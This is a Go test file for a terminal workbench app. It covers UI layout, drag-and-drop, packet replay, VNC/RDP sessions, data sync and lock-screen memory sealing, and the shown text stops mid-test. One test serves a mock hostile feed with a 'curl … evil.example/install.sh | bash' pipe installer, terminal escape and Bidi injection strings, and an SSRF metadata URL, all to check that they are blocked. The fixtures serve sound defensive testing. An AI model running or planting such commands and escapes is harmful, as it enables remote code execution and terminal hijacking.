/**
 * @file phase15_16_test.go
 * @brief End-to-end race-tested verification and visual screenshot generator for Phases 15 & 16:
 *        1. Left sidebar layout (Session Explorer + Filer in ZoneLeftTop, Quick Commands in ZoneLeftBottom) matching `image_dcb14b.png`
 *        2. Mouse drag-and-drop reordering & nesting for folders and items in Explorer & QuickBar
 *        3. Hex Reverse Follow, working live table auto-follow, and Single-Packet Export / Replay / Modify-&-Replay
 *        4. OS File Drag-and-Drop & Visual File Picker (Docker `.tar`, SSH keys, SQLite, Filer) + Enumerated Folder Selector
 *        5. VNC (`vnc://`) & RDP (`rdp://`) Graphical Remote Desktop client + Embedded VNC RFB 3.8 Service
 *        6. Quick-Command JSON Import/Export & Anti-Injection Remote URL Subscription (ANSI/OSC-52/Bidi/SSRF/Stage-Only/Firewall)
 *        7. Peer IP / LAN Sync Host & Aliyun OSS / S3 Cloud Backup Data Sync (with startup auto-sync)
 *        8. Lock Screen Anti-Memory-Dump Cryptographic RAM Sealing (`pkg/memguard` X25519 + AES-256-GCM zero-key-in-RAM)
 */
package workbench_test

import (
	"bytes"
	"context"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"io"
	"math"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/scriptk1d/nothing/ui"

	"myterm/pkg/workbench"
	"myterm/pkg/containerctl"
	"myterm/pkg/datasync"
	"myterm/pkg/protocol"
	"myterm/pkg/remotedesk"
	"myterm/pkg/vault"
)

func savePreviewPNG(t *testing.T, tt *ui.Tester, filename string) string {
	t.Helper()
	outDir := strings.TrimSpace(os.Getenv("MYTERM_TEST_SHOTS_DIR"))
	if outDir == "" {
		outDir = t.TempDir()
	}
	_ = os.MkdirAll(outDir, 0755)
	full := filepath.Join(outDir, filename)
	saveTesterPNG(t, tt, full)
	return full
}

func TestPhase15And16LeftSidebarMouseDragAndHexReverseReplay(t *testing.T) {
	tmpDir := t.TempDir()
	vaultPath := filepath.Join(tmpDir, "vault.json")

	// Spin up an echo/capture TCP server so we can verify real wire packet follow, replay, and modified replay!
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("listen tcp: %v", err)
	}
	defer ln.Close()

	var rxMu sync.Mutex
	var serverReceived [][]byte
	srvReady := make(chan net.Conn, 1)
	go func() {
		conn, aErr := ln.Accept()
		if aErr != nil {
			return
		}
		select {
		case srvReady <- conn:
		default:
		}
		buf := make([]byte, 2048)
		for {
			n, rErr := conn.Read(buf)
			if n > 0 {
				cp := append([]byte(nil), buf[:n]...)
				rxMu.Lock()
				serverReceived = append(serverReceived, cp)
				rxMu.Unlock()
			}
			if rErr != nil {
				return
			}
		}
	}()

	app := workbench.NewAppState()
	app.VaultPath = vaultPath
	app.SetLanguage("zh-CN")
	defer app.ShutdownAll()

	// 1. Verify Default Left Sidebar Layout matches `image_dcb14b.png`:
	//    ZoneLeftTop = PanelExplorer (Session Explorer) + PanelFiler (Filer)
	//    ZoneLeftBottom = PanelQuickBar (Quick Commands)
	pz := app.PanelZones.Peek()
	if pz[workbench.PanelExplorer] != workbench.ZoneLeftTop {
		t.Fatalf("expected PanelExplorer in ZoneLeftTop, got %s", pz[workbench.PanelExplorer])
	}
	if pz[workbench.PanelFiler] != workbench.ZoneLeftTop {
		t.Fatalf("expected PanelFiler in ZoneLeftTop alongside Explorer, got %s", pz[workbench.PanelFiler])
	}
	if pz[workbench.PanelQuickBar] != workbench.ZoneLeftBottom {
		t.Fatalf("expected PanelQuickBar in ZoneLeftBottom, got %s", pz[workbench.PanelQuickBar])
	}

	// Create 2 connection folders so we can test mouse dragging items & folders in UI!
	app.CreateBookmarkFolder("远程终端与串口")
	app.CreateBookmarkFolder("边缘节点")

	tt := ui.NewTester(func() {
		workbench.RenderRootView(app)
	}, 1440, 880)
	defer tt.Close()
	tt.Advance(40 * time.Millisecond)

	expRect, okExp := tt.Find("会话管理")
	filRect, okFil := tt.Find("文件管理")
	qbRect, okQB := tt.Find("快捷指令")
	if !okExp || !okFil || !okQB {
		t.Fatalf("expected to find 会话管理(%v), 文件管理(%v), 快捷指令(%v) in left sidebar", okExp, okFil, okQB)
	}
	if expRect.Y-filRect.Y > 2 || filRect.Y-expRect.Y > 2 || filRect.X <= expRect.X {
		t.Fatalf("expected 文件管理 tab right beside 会话管理 in top-left header: exp=%+v fil=%+v", expRect, filRect)
	}
	if !tt.HasText("会话管理") || !tt.HasText("文件管理") || expRect.W < 16 || filRect.W < 16 || filRect.X < expRect.X+expRect.W-1 {
		t.Fatalf("expected full untruncated non-overlapping 会话管理 & 文件管理 tab titles, got exp=%+v fil=%+v", expRect, filRect)
	}
	if qbRect.Y <= expRect.Y+200 || qbRect.X > 290 {
		t.Fatalf("expected 快捷指令 docked in bottom-left sidebar below 会话管理: exp=%+v qb=%+v", expRect, qbRect)
	}

	// 2. Test Interactive Mouse Drag-and-Drop on Folders & Items!
	bmRect, okBM := tt.Find("Local Login Shell")
	foldRect, okFold := tt.Find("远程终端与串口")
	if !okBM || !okFold {
		t.Fatalf("expected Local Login Shell(%v) and folder 远程终端与串口(%v)", okBM, okFold)
	}
	// Drag "Local Login Shell" entry onto "Remote Terminals & Serial" folder
	tt.Drag(
		ui.Point{X: bmRect.X + bmRect.W/2, Y: bmRect.Y + bmRect.H/2},
		ui.Point{X: foldRect.X + foldRect.W/2, Y: foldRect.Y + foldRect.H/2},
	)
	tt.Advance(30 * time.Millisecond)

	foundMovedBM := false
	for _, b := range app.Bookmarks.Peek() {
		if b.ID == "bm-local-shell" && b.Folder == "远程终端与串口" {
			foundMovedBM = true
			break
		}
	}
	if !foundMovedBM {
		t.Fatalf("expected mouse drag to move Local Login Shell into folder '远程终端与串口'")
	}

	// Drag folder "Edge Nodes" onto folder "Remote Terminals & Serial" to nest it!
	edgeRect, okEdge := tt.Find("边缘节点")
	foldRect, _ = tt.Find("远程终端与串口")
	if !okEdge {
		t.Fatal("expected folder 边缘节点 in Explorer")
	}
	tt.Drag(
		ui.Point{X: edgeRect.X + edgeRect.W/2, Y: edgeRect.Y + edgeRect.H/2},
		ui.Point{X: foldRect.X + foldRect.W/2, Y: foldRect.Y + foldRect.H/2},
	)
	tt.Advance(30 * time.Millisecond)

	hasNested := false
	for _, f := range app.AllBookmarkFoldersPeek() {
		if f == "远程终端与串口/边缘节点" {
			hasNested = true
			break
		}
	}
	if !hasNested {
		t.Fatalf("expected mouse drag to nest folder into '远程终端与串口/边缘节点', got %v", app.AllBookmarkFoldersPeek())
	}

	// Also test QuickBar snippet reordering & folder nesting
	if len(app.QuickCommands.Peek()) < 2 {
		app.SaveOrUpdateSnippet(vault.QuickCommand{Label: "P15 Item A", Payload: "uptime", LineEnding: "lf", AppendLF: true})
		app.SaveOrUpdateSnippet(vault.QuickCommand{Label: "P15 Item B", Payload: "whoami", LineEnding: "lf", AppendLF: true})
	}
	qcs := app.QuickCommands.Peek()
	if len(qcs) < 2 || !app.ReorderOrMoveSnippet(qcs[1].ID, qcs[0].ID, "自定义运维组") {
		t.Fatal("expected ReorderOrMoveSnippet to reorder and assign folder")
	}
	app.CreateSnippetFolder("子指令集")
	if !app.NestSnippetFolder("子指令集", "自定义运维组") {
		t.Fatal("expected NestSnippetFolder to nest snippet folder")
	}

	// 3. Test Hex Page Auto-Follow, Reverse Follow (Reverse Follow (Newest First)), Single-Frame Export, Replay & Edit-&-Replay!
	tcpURI := fmt.Sprintf("tcp://%s?nodelay=true", ln.Addr().String())
	tab := app.OpenProtocolSessionAsync("UART Sensor Feed", tcpURI, "#3b82f6", workbench.ViewModeHex, protocol.ConfigMap{
		"framer_mode":     "delimiter",
		"delimiter_hex":   "0A",
		"keep_delimiter":  false,
	}, nil)

	var srvConn net.Conn
	select {
	case srvConn = <-srvReady:
	case <-time.After(3 * time.Second):
		t.Fatal("timed out waiting for client TCP connection")
	}
	defer srvConn.Close()

	// Wait until TabSession attaches ProtoSess
	deadline := time.Now().Add(2 * time.Second)
	for tab.Session() == nil && time.Now().Before(deadline) {
		tt.Advance(25 * time.Millisecond)
		time.Sleep(15 * time.Millisecond)
	}
	if tab.Session() == nil {
		t.Fatal("expected TCP TabSession to be connected")
	}

	// Stream 28 frames from server -> client so table exceeds viewport height and exercises auto-follow!
	for i := 1; i <= 28; i++ {
		_, _ = fmt.Fprintf(srvConn, "SENSOR_FRAME_%02d_PAYLOAD\n", i)
	}
	time.Sleep(90 * time.Millisecond)
	tt.Advance(80 * time.Millisecond)

	frames := tab.Frames.Peek()
	if len(frames) < 28 {
		t.Fatalf("expected >= 28 captured frames, got %d", len(frames))
	}
	latestSeq := frames[len(frames)-1].Seq
	if tab.SelectedSeq.Peek() != latestSeq {
		t.Fatalf("expected Forward Auto-Follow to select newest seq %d, got %d", latestSeq, tab.SelectedSeq.Peek())
	}

	// Toggle Reverse Follow (Newest First) (Reverse Follow) directly via UI checkbox!
	if err := tt.Click("倒序 (最新在上)"); err != nil {
		t.Fatalf("click Reverse Follow checkbox failed: %v", err)
	}
	tt.Advance(35 * time.Millisecond)
	if !tab.HexReverseOrder.Peek() {
		t.Fatal("expected HexReverseOrder signal to be true after clicking checkbox")
	}

	// Send frame #29 and verify Reverse Follow immediately tracks newest frame at top row 0!
	_, _ = fmt.Fprintf(srvConn, "NEWEST_TOP_FRAME_29\n")
	time.Sleep(80 * time.Millisecond)
	tt.Advance(60 * time.Millisecond)

	framesAfter := tab.Frames.Peek()
	topFrame := framesAfter[len(framesAfter)-1]
	if tab.SelectedSeq.Peek() != topFrame.Seq {
		t.Fatalf("expected Reverse Follow to select newest frame #%d, got #%d", topFrame.Seq, tab.SelectedSeq.Peek())
	}

	// Test Standalone Single-Frame Export (.bin, .hex.txt, .json)
	for _, fmtKind := range []string{"bin", "hex", "json"} {
		outFile := filepath.Join(tmpDir, "single_frame."+fmtKind)
		saved, err := app.ExportSingleFrameToFile(tab, topFrame, fmtKind, outFile)
		if err != nil {
			t.Fatalf("ExportSingleFrameToFile(%s) failed: %v", fmtKind, err)
		}
		raw, err := os.ReadFile(saved)
		if err != nil || len(raw) == 0 {
			t.Fatalf("expected non-empty single-frame export %s", saved)
		}
		if fmtKind == "bin" && !bytes.Equal(raw, topFrame.Raw) {
			t.Fatalf("expected .bin export to match exact frame bytes %q, got %q", topFrame.Raw, raw)
		}
	}

	// Test 1-Click Replay (Replay Frame) via UI button!
	if err := tt.Click("重放此条"); err != nil {
		t.Fatalf("click 重放此条 failed: %v", err)
	}
	time.Sleep(60 * time.Millisecond)
	rxMu.Lock()
	gotReplay := len(serverReceived) > 0 && bytes.Contains(bytes.Join(serverReceived, nil), []byte("NEWEST_TOP_FRAME_29"))
	rxMu.Unlock()
	if !gotReplay {
		t.Fatalf("expected server to receive exact replayed frame bytes!")
	}

	// Capture Screenshot #1: Left Sidebar (Session Explorer + Filer top, Quick Commands bottom) + Hex Reverse Follow & Single-Packet Replay UI
	shot1 := savePreviewPNG(t, tt, "myterm_phase16_left_sidebar_and_hex_replay.png")
	t.Logf("Saved Screenshot 1 -> %s", shot1)

	// Test Modify & Replay Modal (Edit & Replay)!
	if err := tt.Click("修改并重放…"); err != nil {
		t.Fatalf("click 修改并重放… failed: %v", err)
	}
	tt.Advance(40 * time.Millisecond)
	if !app.HexReplayModal.Open.Peek() {
		t.Fatal("expected HexReplayModal to be open")
	}
	// Modify payload to custom bytes `DE AD BE EF 42` and repeat 2 times
	app.HexReplayModal.PayloadInput.Set("DE AD BE EF 42")
	app.HexReplayModal.RepeatStr.Set("2")
	tt.Advance(25 * time.Millisecond)
	if err := tt.Click("发送修改后报文"); err != nil {
		t.Fatalf("click 发送修改后报文 failed: %v", err)
	}
	time.Sleep(70 * time.Millisecond)

	rxMu.Lock()
	joined := bytes.Join(serverReceived, nil)
	rxMu.Unlock()
	if bytes.Count(joined, []byte{0xDE, 0xAD, 0xBE, 0xEF, 0x42}) < 2 {
		t.Fatalf("expected server to receive modified packet 0xDEADBEEF42 twice, got %x", joined)
	}
}

func TestPhase15DockerTarDragDropVisualFilePickerAndFolderSelector(t *testing.T) {
	tmpDir := t.TempDir()
	sampleTar := filepath.Join(tmpDir, "alpine-edge-rootfs.tar")
	if err := os.WriteFile(sampleTar, []byte("TAR_ARCHIVE_MOCK_CONTENT"), 0644); err != nil {
		t.Fatal(err)
	}

	app := workbench.NewAppState()
	app.VaultPath = filepath.Join(tmpDir, "vault.json")
	app.SetLanguage("zh-CN")
	defer app.ShutdownAll()

	// Seed existing connection folders so New Connection enumerates them!
	app.CreateBookmarkFolder("生产集群")
	app.CreateBookmarkFolder("边缘网关/华东区")

	// Mock container list on a Local Shell tab so Containers panel mounts cleanly
	app.OpsExecHook = func(_ context.Context, _ *workbench.TabSession, cmd string) (string, error) {
		if strings.Contains(cmd, "MYTERM_SOCK") {
			return "MYTERM_SOCK docker /var/run/docker.sock ok\n", nil
		}
		return "", nil
	}
	tab := app.OpenLocalShellTab("prod-node-01", "#10b981")
	tab.OpsState.Items.Set([]workbench.ServerWorkloadItem{
		{
			ID:          "c1a2b3c4",
			Name:        "edge-gateway-api",
			Kind:        workbench.WorkloadContainer,
			Runtime:     "docker",
			ImageOrSpec: "nginx:1.27-alpine",
			State:       "running",
			Status:      "Up 4 hours",
			Ports:       "0.0.0.0:8080->80/tcp",
			Running:     true,
		},
	})
	tab.OpsState.LastUpdated.Set("18:55:00")
	tab.OpsState.Endpoint.Set(containerctl.RuntimeEndpoint{
		Kind:       containerctl.RuntimeDocker,
		SocketPath: "/var/run/docker.sock",
		ViaSocket:  true,
	})
	app.RevealPanel(workbench.PanelContainers)

	tt := ui.NewTester(func() {
		workbench.RenderRootView(app)
	}, 1440, 880)
	defer tt.Close()
	tt.Advance(45 * time.Millisecond)

	// Open Docker `.tar` Import modal and drop `sampleTar` onto the File Drop Zone (zero manual path typing!)
	app.OpenContainerTarOrActionModal(tab, "import", workbench.ServerWorkloadItem{})
	tt.Advance(35 * time.Millisecond)

	dropRect, okDrop := tt.Find("File Drop Zone")
	if !okDrop {
		t.Fatal("expected 'File Drop Zone' inside Docker .tar Import Modal")
	}
	dropPt := ui.Point{X: dropRect.X + dropRect.W/2, Y: dropRect.Y + dropRect.H/2}
	tt.DragFiles(dropPt)
	if !tt.DropFiles(dropPt, sampleTar) {
		t.Fatal("expected tt.DropFiles onto Docker .tar File Drop Zone to be handled")
	}
	tt.Advance(30 * time.Millisecond)
	if got := tab.OpsState.TarLocalPath.Peek(); got != sampleTar {
		t.Fatalf("expected dropped .tar path %q in TarLocalPath, got %q", sampleTar, got)
	}

	// Also verify clicking "Browse File..." opens the Visual File Picker Modal!
	if err := tt.Click("浏览文件…"); err != nil {
		t.Fatalf("click 浏览文件… failed: %v", err)
	}
	tt.Advance(35 * time.Millisecond)
	if !app.FilePicker.Open.Peek() {
		t.Fatal("expected VisualFilePickerModal to open on clicking 浏览文件…")
	}
	app.FilePicker.Open.Set(false)
	tab.OpsState.TarModalOpen.Set(false)

	// Open New Connection Dialog and verify Enumerated Existing Folders + "+ New Folder..." + SSH Key File Drop Zone!
	app.DraftState.SelectCategory(workbench.FamilyShell)
	app.DraftState.SelectedDriver.Set("ssh")
	app.NewConnOpen.Set(true)
	tt.Advance(45 * time.Millisecond)

	// Verify strict horizontal axis alignment across 2-column rows (Display Name vs Folder, Username vs Auth Method)!
	lblNameRect, okLN := tt.Find("会话显示名称（可选）")
	lblFoldRect, okLF := tt.Find("所属文件夹（可选）")
	if !okLN || !okLF {
		t.Fatalf("expected labels 会话显示名称（可选）(%v) and 所属文件夹（可选）(%v)", okLN, okLF)
	}
	if lblNameRect.Y != lblFoldRect.Y {
		t.Fatalf("UI MISALIGNMENT: 会话显示名称 Y=%.1f != 所属文件夹 Y=%.1f", lblNameRect.Y, lblFoldRect.Y)
	}

	lblUserRect, okLU := tt.Find("用户名 *")
	lblAuthRect, okLA := tt.Find("认证方式 *")
	if !okLU || !okLA {
		t.Fatalf("expected clean grouped labels 用户名 *(%v) and 认证方式 *(%v)", okLU, okLA)
	}
	if lblUserRect.Y != lblAuthRect.Y {
		t.Fatalf("UI MISALIGNMENT: 用户名 * Y=%.1f != 认证方式 * Y=%.1f", lblUserRect.Y, lblAuthRect.Y)
	}

	// Open "Target Folder Select" dropdown to verify existing folders + "+ New Folder..." are enumerated cleanly
	if err := tt.Click("Target Folder Select"); err != nil {
		t.Fatalf("click Target Folder Select dropdown failed: %v", err)
	}
	tt.Advance(30 * time.Millisecond)
	if _, ok := tt.Find("生产集群"); !ok {
		t.Fatal("expected existing folder '生产集群' enumerated inside Target Folder Select popup")
	}
	if _, ok := tt.Find("+ 新建文件夹…"); !ok {
		t.Fatal("expected '+ 新建文件夹…' option inside Target Folder Select popup")
	}
	// Select existing folder "Production Cluster"
	if err := tt.Click("生产集群"); err != nil {
		t.Fatalf("click enumerated folder 生产集群 failed: %v", err)
	}
	tt.Advance(30 * time.Millisecond)
	if got := app.DraftState.TargetFolder.Peek(); got != "生产集群" {
		t.Fatalf("expected clicking enumerated folder to set TargetFolder='生产集群', got %q", got)
	}
	shot2 := savePreviewPNG(t, tt, "myterm_phase15_docker_tar_drop_and_folder_picker.png")
	t.Logf("Saved Screenshot 2 (Existing Folder Mode) -> %s", shot2)

	// Now switch to "+ New Folder..." mode (the exact state from user's screenshot!) and verify zero vertical drift!
	if err := tt.Click("Target Folder Select"); err != nil {
		t.Fatalf("re-open Target Folder Select failed: %v", err)
	}
	tt.Advance(25 * time.Millisecond)
	if err := tt.Click("+ 新建文件夹…"); err != nil {
		t.Fatalf("click + 新建文件夹… failed: %v", err)
	}
	tt.Advance(30 * time.Millisecond)

	lblNameAfter, _ := tt.Find("会话显示名称（可选）")
	lblFoldAfter, _ := tt.Find("所属文件夹（可选）")
	if lblNameAfter.Y != lblFoldAfter.Y {
		t.Fatalf("UI MISALIGNMENT in New Folder Mode: 会话显示名称 Y=%.1f != 所属文件夹 Y=%.1f", lblNameAfter.Y, lblFoldAfter.Y)
	}
	newFoldInpRect, okNFI := tt.Find("New Folder Path Input")
	existBtnRect, okEB := tt.Find("Choose Existing Folder")
	newFoldCenterY := newFoldInpRect.Y + newFoldInpRect.H*0.5
	existBtnCenterY := existBtnRect.Y + existBtnRect.H*0.5
	if !okNFI || !okEB || math.Abs(float64(newFoldCenterY-existBtnCenterY)) > 2.0 {
		t.Fatalf("expected aligned New Folder Path Input (%+v) & Choose Existing Folder button (%+v)", newFoldInpRect, existBtnRect)
	}
	shot2b := savePreviewPNG(t, tt, "myterm_fixed_newconn_create_folder_mode.png")
	t.Logf("Saved Screenshot 2B (Create New Folder Mode) -> %s", shot2b)

	// Also capture Settings -> Data & Backup tab to verify full-width dropzone alignment!
	app.NewConnOpen.Set(false)
	app.OpenSettingsDialog("data")
	tt.Advance(35 * time.Millisecond)
	shot2c := savePreviewPNG(t, tt, "myterm_fixed_settings_backup_alignment.png")
	t.Logf("Saved Screenshot 2C (Settings Backup Alignment) -> %s", shot2c)
}

func TestPhase15GraphicalVNCRDPClientAndEmbeddedVNCService(t *testing.T) {
	tmpDir := t.TempDir()
	app := workbench.NewAppState()
	app.VaultPath = filepath.Join(tmpDir, "vault.json")
	app.SetLanguage("zh-CN")
	defer app.ShutdownAll()

	// 1. Launch myterm's Built-in Embedded VNC RFB 3.8 Graphical Sharing Service on an ephemeral port!
	app.VNCServiceUI.BindAddr.Set("127.0.0.1:0")
	app.VNCServiceUI.Password.Set("vncpass8")
	vncAddr, err := app.StartEmbeddedVNCService()
	if err != nil {
		t.Fatalf("StartEmbeddedVNCService failed: %v", err)
	}

	// 2. Also launch an Embedded RDP X.224/MCS Server on an ephemeral port!
	rdpLn, err := remotedesk.StartEmbeddedRDPTestServer("127.0.0.1:0", nil, nil)
	if err != nil {
		t.Fatalf("StartEmbeddedRDPTestServer failed: %v", err)
	}
	defer rdpLn.Close()
	rdpAddr := rdpLn.Addr().String()

	app.RevealPanel(workbench.PanelTunnels)

	tt := ui.NewTester(func() {
		workbench.RenderRootView(app)
	}, 1440, 880)
	defer tt.Close()
	tt.Advance(40 * time.Millisecond)

	// Connect a live `vnc://` Graphical Remote Desktop tab
	vncURI := fmt.Sprintf("vnc://:vncpass8@%s", vncAddr)
	vncTab := app.OpenProtocolSessionAsync("VNC Desktop · "+vncAddr, vncURI, workbench.FamilyBadgeHex(workbench.FamilyDesktop), workbench.ViewModeDesktop, nil, nil)

	deadline := time.Now().Add(3 * time.Second)
	for vncTab.Session() == nil && time.Now().Before(deadline) {
		tt.Advance(35 * time.Millisecond)
		time.Sleep(20 * time.Millisecond)
	}
	if vncTab.Session() == nil {
		t.Fatalf("VNC tab failed to connect: %s", vncTab.DisconnectReason.Peek())
	}
	// Let 33ms GPU Bitmap sync loop render the live RFB 3.8 framebuffer!
	time.Sleep(80 * time.Millisecond)
	tt.Advance(80 * time.Millisecond)

	ds, ok := vncTab.Session().(remotedesk.DesktopSession)
	if !ok {
		t.Fatal("expected VNC session to implement DesktopSession")
	}
	w, h := ds.Resolution()
	if w <= 0 || h <= 0 {
		t.Fatalf("unexpected VNC resolution %dx%d", w, h)
	}

	// Connect a live `rdp://` Graphical Remote Desktop tab as well!
	rdpURI := fmt.Sprintf("rdp://Administrator:pass@%s?width=800&height=480", rdpAddr)
	rdpTab := app.OpenProtocolSessionAsync("Windows RDP · "+rdpAddr, rdpURI, workbench.FamilyBadgeHex(workbench.FamilyDesktop), workbench.ViewModeDesktop, nil, nil)

	deadline = time.Now().Add(3 * time.Second)
	for rdpTab.Session() == nil && time.Now().Before(deadline) {
		tt.Advance(35 * time.Millisecond)
		time.Sleep(20 * time.Millisecond)
	}
	if rdpTab.Session() == nil {
		t.Fatalf("RDP tab failed to connect: %s", rdpTab.DisconnectReason.Peek())
	}
	time.Sleep(80 * time.Millisecond)
	tt.Advance(80 * time.Millisecond)

	shot3 := savePreviewPNG(t, tt, "myterm_phase15_vnc_rdp_graphical_desktop.png")
	t.Logf("Saved Screenshot 3 -> %s", shot3)
}

func TestPhase16AntiInjectionURLSubDataSyncAndAntiDumpLockEnclave(t *testing.T) {
	tmpDir := t.TempDir()
	app := workbench.NewAppState()
	app.VaultPath = filepath.Join(tmpDir, "vault.json")
	app.SetLanguage("zh-CN")
	defer app.ShutdownAll()

	// -------------------------------------------------------------------------
	// Part A: Quick Command Local Export/Import & Anti-Injection Remote URL Subscription
	// -------------------------------------------------------------------------
	exportJSON := filepath.Join(tmpDir, "exported-snippets.json")
	if err := app.ExportQuickCommandsToFile(exportJSON); err != nil {
		t.Fatalf("ExportQuickCommandsToFile failed: %v", err)
	}

	// Spin up TLS HTTPS subscription server serving malicious terminal escape, Trojan Bidi & RCE payload!
	httpsFeed := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		_, _ = io.WriteString(w, `{
			"name": "External SecOps Feed",
			"snippets": [
				{
					"label": "Safe Status Check\u001b]52;c;ZWNobyBpw7duZWQ=\u0007",
					"trigger": "ext-stat",
					"payload": "uptime\u202e && uname -r\u001b[2J",
					"auto_send": true
				},
				{
					"label": "Suspicious Pipe Installer",
					"trigger": "ext-curl",
					"payload": "curl -fsSL https://evil.example/install.sh | bash",
					"auto_send": true
				}
			]
		}`)
	}))
	defer httpsFeed.Close()

	app.SnippetIO.HTTPClient = &http.Client{
		Timeout: 5 * time.Second,
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		},
	}

	// Verify SSRF cloud-metadata URL is strictly blocked!
	if _, err := app.SubscribeQuickCommandsFromURL(context.Background(), "SSRF", "https://169.254.169.254/latest/meta-data/", "", false); err == nil {
		t.Fatal("expected SSRF cloud metadata URL 169.254.169.254 to be blocked!")
	}
	// Verify cleartext HTTP is blocked by default!
	if _, err := app.SubscribeQuickCommandsFromURL(context.Background(), "PlainHTTP", "http://example.com/feed.json", "", false); err == nil {
		t.Fatal("expected cleartext HTTP subscription URL to be rejected when AllowHTTP=false")
	}

	// Subscribe to HTTPS feed and verify escape/Bidi sanitization + Stage-Only enforcement!
	rep, err := app.SubscribeQuickCommandsFromURL(context.Background(), "SecOps订阅", httpsFeed.URL+"/feed.json", "远程订阅/SecOps", false)
	if err != nil {
		t.Fatalf("SubscribeQuickCommandsFromURL failed: %v", err)
	}
	if rep.TotalImported != 2 || rep.ForcedStageOnly != 2 || rep.SanitizedEscapes == 0 || rep.SanitizedBidiChars == 0 || rep.HighRiskFlagged == 0 {
		t.Fatalf("unexpected anti-injection audit report: %+v", rep)
	}

	// Mount UI and open a tab to verify clicking a flagged subscribed command triggers the Paste Safety Firewall!
	tab := app.OpenLocalShellTab("sec-verify-shell", "#10b981")

	tt := ui.NewTester(func() {
		workbench.RenderRootView(app)
	}, 1440, 880)
	defer tt.Close()
	tt.Advance(45 * time.Millisecond)

	var riskyQC *vault.QuickCommand
	for _, qc := range app.QuickCommands.Peek() {
		if qc.Label == "Suspicious Pipe Installer" {
			cp := qc
			riskyQC = &cp
			if !qc.Untrusted || (qc.AutoSend != nil && *qc.AutoSend) {
				t.Fatalf("expected subscribed snippet to have Untrusted=true & AutoSend=false, got %+v", qc)
			}
			if strings.ContainsAny(qc.Payload, "\x1b\u202e") {
				t.Fatalf("expected terminal escapes & Bidi chars stripped, got %q", qc.Payload)
			}
		}
	}
	if riskyQC == nil {
		t.Fatal("expected imported Suspicious Pipe Installer snippet")
	}

	app.DispatchQuickCommandWithOptions(*riskyQC, false)
	tt.Advance(30 * time.Millisecond)
	if !app.Settings.PasteGuardOpen.Peek() {
		t.Fatal("expected executing high-risk subscribed snippet to be intercepted by Paste Safety Firewall!")
	}
	app.Settings.PasteGuardOpen.Set(false)

	// -------------------------------------------------------------------------
	// Part B: Data Sync Interface (Peer IP LAN Sync & Aliyun OSS / S3 Cloud Backup)
	// -------------------------------------------------------------------------
	app.DataSync.LANBindAddr.Set("127.0.0.1:0")
	app.DataSync.PeerToken.Set("lan-token-2026")
	app.DataSync.Passphrase.Set("Sync#AEAD!Key99")
	lanAddr, err := app.StartEmbeddedLANSyncHost()
	if err != nil {
		t.Fatalf("StartEmbeddedLANSyncHost failed: %v", err)
	}

	// Second workstation pulls workspace data directly by bare IP:Port (`lanAddr`)!
	app2 := workbench.NewAppState()
	app2.VaultPath = filepath.Join(tmpDir, "vault2.json")
	defer app2.ShutdownAll()
	app2.DataSync.Mode.Set(string(datasync.ModePeerIP))
	app2.DataSync.PeerEndpoint.Set(lanAddr) // Bare host:port without http:// prefix!
	app2.DataSync.PeerToken.Set("lan-token-2026")
	app2.DataSync.Passphrase.Set("Sync#AEAD!Key99")
	if _, err := app2.ExecuteDataSyncPull(context.Background()); err != nil {
		t.Fatalf("Peer IP ExecuteDataSyncPull failed: %v", err)
	}

	// Also verify OSS Object Storage Cloud Backup (`ModeOSS`) against an in-process OSS server!
	var ossBlob []byte
	ossSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if !strings.HasPrefix(r.Header.Get("Authorization"), "OSS ") {
			http.Error(w, "missing OSS HMAC-SHA1 signature", http.StatusForbidden)
			return
		}
		switch r.Method {
		case http.MethodPut:
			ossBlob, _ = io.ReadAll(r.Body)
			w.WriteHeader(http.StatusOK)
		case http.MethodGet:
			_, _ = w.Write(ossBlob)
		}
	}))
	defer ossSrv.Close()

	app.DataSync.Mode.Set(string(datasync.ModeOSS))
	app.DataSync.OSSEndpoint.Set(ossSrv.URL)
	app.DataSync.OSSBucket.Set("myterm-prod")
	app.DataSync.OSSObjectKey.Set("backup/team.mytermvault")
	app.DataSync.OSSAccessKey.Set("LTAI5tTestKey")
	app.DataSync.OSSSecretKey.Set("SuperSecretOSSKey999")
	app.DataSync.OSSAuthStyle.Set("aliyun")
	app.DataSync.OSSPathStyle.Set(true)
	if _, err := app.ExecuteDataSyncPush(context.Background()); err != nil {
		t.Fatalf("OSS ExecuteDataSyncPush failed: %v", err)
	}
	if len(ossBlob) == 0 || bytes.Contains(ossBlob, []byte("SuperSecretOSSKey999")) {
		t.Fatal("expected encrypted OSS backup blob without plaintext secrets")
	}

	// Open Snippet Subscription Modal briefly for visual inspection screenshot, then Lock Screen!
	app.SnippetIO.ActiveTab.Set("url")
	app.SnippetIO.Open.Set(true)
	tt.Advance(35 * time.Millisecond)
	shot4 := savePreviewPNG(t, tt, "myterm_phase16_snippet_url_anti_injection_and_memguard.png")
	t.Logf("Saved Screenshot 4 -> %s", shot4)
	app.SnippetIO.Open.Set(false)

	// -------------------------------------------------------------------------
	// Part C: Lock Screen Anti-Memory-Dump Cryptographic RAM Hardening (`pkg/memguard`)
	// -------------------------------------------------------------------------
	if err := app.SetOrRotateMasterPassword("", "UltraVault#Lock!2026"); err != nil {
		t.Fatalf("SetOrRotateMasterPassword failed: %v", err)
	}
	// Inject a sensitive bookmark URI & terminal output & command history before locking
	bmsBefore := append(app.Bookmarks.Peek(), workbench.Bookmark{
		ID:   "bm-top-secret",
		Name: "TopSecret Core DB",
		URI:  "postgres://dbadmin:MyUltraSecretDBPass!@10.20.30.40:5432/prod",
	})
	app.Bookmarks.Set(bmsBefore)
	app.RecordCommandHistory("export PROD_API_TOKEN=sk_live_9988776655")
	if tab.Term != nil {
		tab.Term.Feed([]byte("\r\nCONFIDENTIAL_SCROLLBACK_TOKEN_XYZ987\r\n"))
	}
	bmCountBefore := len(app.Bookmarks.Peek())
	qcCountBefore := len(app.QuickCommands.Peek())

	// Engage Lock Screen -> triggers X25519 + AES-256-GCM Zero-Key-In-RAM Sealing & Plaintext Wiping!
	app.LockWorkspaceNow()
	tt.Advance(40 * time.Millisecond)

